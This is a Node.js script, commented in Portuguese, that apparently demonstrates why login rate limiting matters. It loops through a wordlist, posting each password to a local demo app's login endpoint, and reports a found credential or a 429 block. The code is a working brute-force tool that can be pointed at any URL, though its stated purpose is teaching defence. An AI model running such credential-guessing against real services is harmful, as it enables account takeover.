// Demonstra, contra o app LOCAL de demo, por que o rate limit de login importa.
// Percorre uma wordlist tentando autenticar (equivalente ao Burp Intruder).
// Na branch sem limite, roda até o fim; na branch corrigida, leva 429 após 3 tentativas.
// Uso: npm run brute-force -- joao@cliente.dev
import fs from 'node:fs';
import path from 'node:path';

const API = process.env.API_URL || 'http://localhost:3001';
const email = process.argv[2] || 'joao@cliente.dev';
const senhas = fs.readFileSync(path.join(import.meta.dirname, 'wordlist.txt'), 'utf8').split('\n').filter(Boolean);

console.log(`🎯 Alvo: ${email}  |  ${senhas.length} senhas na wordlist\n`);
for (const [i, senha] of senhas.entries()) {
  const r = await fetch(`${API}/api/auth/login`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ email, senha }),
  });
  console.log(`${String(i + 1).padStart(3)}  ${senha.padEnd(14)} -> HTTP ${r.status}`);
  if (r.status === 200) {
    console.log(`\n✅ Credencial válida encontrada: ${senha}`);
    process.exit(0);
  }
  if (r.status === 429) {
    console.log(`\n🛡️  Rate limit do backend bloqueou: ${(await r.json()).erro}`);
    process.exit(1);
  }
}
console.log('\nNenhuma senha da lista funcionou.');
